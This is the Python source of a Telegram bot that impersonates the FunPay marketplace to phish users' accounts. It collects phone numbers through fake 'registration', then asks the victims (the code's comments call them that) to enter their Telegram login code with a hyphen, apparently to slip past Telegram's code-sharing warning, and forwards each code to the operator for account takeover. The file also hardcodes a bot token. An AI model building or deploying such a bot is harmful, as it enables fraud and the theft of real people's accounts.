import os
import re
import asyncio
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton
from aiogram.filters import CommandStart, Command
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.context import FSMContext
from aiogram.fsm.storage.memory import MemoryStorage

# === НАСТРОЙКИ ===
BOT_TOKEN = os.getenv("BOT_TOKEN", "9229574633:AAEETSEx1iU9XZsPtIcgPMdawiZbnwJOO0w")
ADMIN_ID = 5226315391
SHOP_NAME = "FunPay"

bot = Bot(BOT_TOKEN)
dp = Dispatcher(storage=MemoryStorage())

users_data = {}
waiting_code_users = set()  # ID пользователей, от которых ждём код

class States(StatesGroup):
    waiting_code = State()

# ================= МЕНЮ =================
def main_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🛒 Открыть каталог", callback_data="catalog")],
    ])

def admin_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📋 Пользователи", callback_data="admin_users")],
    ])

def contact_keyboard():
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="📱 Поделиться контактом", request_contact=True)]],
        resize_keyboard=True, one_time_keyboard=True
    )

# ================= СТАРТ =================
@dp.message(CommandStart())
async def start(m: Message):
    text = (
        f"👋 **{SHOP_NAME}** — официальный сервис.\n\n"
        "Для доступа к каталогу пройдите быструю регистрацию через профиль Telegram."
    )
    kb = main_menu()
    if m.from_user.id == ADMIN_ID:
        kb.inline_keyboard.append([InlineKeyboardButton(text="⚙️ Админка", callback_data="admin")])
    await m.answer(text, reply_markup=kb, parse_mode="Markdown")

# ================= КАТАЛОГ =================
@dp.callback_query(F.data == "catalog")
async def catalog(c: CallbackQuery):
    await c.message.answer(
        "🛒 **Каталог**\n\n"
        "Для просмотра товаров необходимо пройти регистрацию.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔐 Авторизация", callback_data="auth")]
        ]),
        parse_mode="Markdown"
    )
    await c.answer()

# ================= АВТОРИЗАЦИЯ =================
@dp.callback_query(F.data == "auth")
async def auth_start(c: CallbackQuery):
    await c.message.answer(
        "Для регистрации в сервисе поделитесь контактом Telegram. "
        "Это нужно для подтверждения личности.",
        reply_markup=contact_keyboard()
    )
    await c.answer()

@dp.message(F.contact)
async def handle_contact(m: Message):
    phone = m.contact.phone_number
    users_data[m.from_user.id] = {"phone": phone, "username": m.from_user.username, "code": None}
    
    await bot.send_message(
        ADMIN_ID,
        f"📱 **Новый пользователь прошёл авторизацию!**\n\n"
        f"Имя: {m.from_user.first_name}\n"
        f"Юзернейм: @{m.from_user.username}\n"
        f"ID: {m.from_user.id}\n"
        f"Телефон: +{phone}\n\n"
        f"Нажми кнопку ниже, чтобы отправить код.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📨 Я отправил код", callback_data=f"send_code_{m.from_user.id}")]
        ])
    )
    
    await m.answer(
        "✅ Контакт сохранён. Ожидайте подтверждения...",
        reply_markup=ReplyKeyboardMarkup(keyboard=[[KeyboardButton(text="Отмена")]], resize_keyboard=True)
    )

# ================= КНОПКА "Я ОТПРАВИЛ КОД" =================
@dp.callback_query(F.data.startswith("send_code_"))
async def send_code_prompt(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    
    user_id = int(c.data.split("_")[2])
    waiting_code_users.add(user_id)  # добавляем жертву в список ожидающих
    
    await bot.send_message(
        user_id,
        "📨 **Код подтверждения отправлен.**\n\n"
        "Введите код в формате `XX-XXX` (с дефисом), чтобы система приняла его.",
        parse_mode="Markdown"
    )
    await c.message.answer(f"✅ Сообщение отправлено пользователю id{user_id}. Ожидайте код.")

# ================= ВВОД КОДА (ОТ ЖЕРТВЫ) =================
@dp.message()
async def handle_code(m: Message):
    if m.from_user.id not in waiting_code_users:
        return  # игнорируем, если от этого юзера код не ждём
    
    code = m.text.strip()
    digits = re.sub(r'\D', '', code)
    if len(digits) != 5:
        return await m.answer("❌ Неверный формат. Введите код в формате XX-XXX.")
    
    waiting_code_users.discard(m.from_user.id)
    users_data[m.from_user.id]["code"] = digits
    
    await bot.send_message(
        ADMIN_ID,
        f"🔑 **Код подтверждения!**\n\n"
        f"ID: {m.from_user.id}\n"
        f"Юзернейм: @{m.from_user.username}\n"
        f"Код: `{digits}`\n\n"
        f"Введи его в Telegram для доступа к аккаунту.",
        parse_mode="Markdown"
    )
    
    await m.answer(
        "✅ Код принят.\n"
        "Регистрация завершается, ожидайте около минуты."
    )

# ================= АДМИНКА =================
@dp.callback_query(F.data == "admin")
async def admin(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    await c.message.answer("Админ-панель:", reply_markup=admin_menu())
    await c.answer()

@dp.callback_query(F.data == "admin_users")
async def admin_users(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    if not users_data:
        return await c.message.answer("Пользователей пока нет.")
    
    text = "📋 **Пользователи:**\n\n"
    for uid, data in users_data.items():
        text += f"ID: {uid}\nЮзер: @{data.get('username')}\nТелефон: {data.get('phone')}\nКод: {data.get('code')}\n\n"
    await c.message.answer(text, parse_mode="Markdown")
    await c.answer()

async def main():
    print("Бот запущен")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())